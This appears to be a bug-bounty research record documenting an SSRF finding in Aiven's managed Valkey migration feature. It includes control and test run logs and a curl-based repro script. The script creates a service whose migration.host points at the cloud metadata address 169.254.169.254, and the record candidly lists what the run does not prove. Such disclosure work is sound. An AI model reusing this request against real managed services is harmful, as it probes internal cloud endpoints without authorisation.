run 2026-12-07 15:09-15:12 EET by the aiven lane, our own measurement, not a public source

This capture is the machine record of the run that the C61 row's asymmetry anchor quotes, copied from
programmes/aiven/findings/valkey-migration-host-filter/PROOF.json (zt-proof/1, verdict proven-clean,
2026-12-07T15:09). The record is the only anchor for the asymmetry: no public report of this shape on a
managed data service was found on 2026-12-07.

Control run, --host 127.0.0.1:

create_status=400 project=bugcrowdninja-b0e3-b plan=free-1 cloud=do-sfo host=127.0.0.1 port=80
create_refused message=Invalid 'user_config': Invalid input for migration.host: Invalid hostname: localhost is not allowed
dial_result=create_refused

Test run, --host 169.254.169.254:

create_status=200 project=bugcrowdninja-b0e3-b plan=free-1 cloud=do-sfo host=169.254.169.254 port=80
create_accepted service=valkey-av1proof-1796652702 t=0s
t=1.9s service_state=REBUILDING
t=178.2s service_state=RUNNING
t=178.4s migration_status=failed method=replication error=Protocol Error: b'HTTP/1.1 400 Bad Request'
dial_result=target_answered_with_http_status_line

What the record does not establish: the two runs shared the host network (no namespace was available), so a
divergence produced outside the target is not excluded; and the far end answered the Redis handshake with
400, so the run shows a dial and a reachable address class, not credential retrieval.

The call this record answers, added 2026-12-10 from the run's own script at
programmes/aiven/findings/valkey-migration-host-filter/repro.sh in the same tree. It is here because the record
above prints the outcome and not the request, and a row whose Shape quotes a result line gives a reader nothing
to send. The api() helper is shown because it carries the headers.

```
api() { local m="$1" p="$2" d="${3:-}"
  if [ -n "$d" ]; then curl -s -m 60 -o "$BODY" -w '%{http_code}' -X "$m" -H "Authorization: aivenv1 $TOKEN" -H 'Content-Type: application/json' --data-binary "$d" "$API$p"
  else curl -s -m 60 -o "$BODY" -w '%{http_code}' -X "$m" -H "Authorization: aivenv1 $TOKEN" "$API$p"; fi; }

  st=$(api POST "/v1/project/$PROJECT/service" "$(jq -nc --arg n "$SVC" --arg c "$CLOUD" --arg p "$PLAN" '{service_name:$n,service_type:"valkey",plan:$p,cloud:$c,user_config:{migration:{host:"169.254.169.254",port:80,username:"default",password:"x",ssl:false}}}')")
  snap "create-service" "$st" "POST /v1/project/$PROJECT/service with migration.host=169.254.169.254:80"
```

Resolved: POST to /v1/project/<project>/service with `Authorization: aivenv1 $TOKEN` and
`Content-Type: application/json`, and a JSON body whose `user_config.migration.host` is the address the caller
chose. The token is a shell variable in the script; no credential value is in this capture.
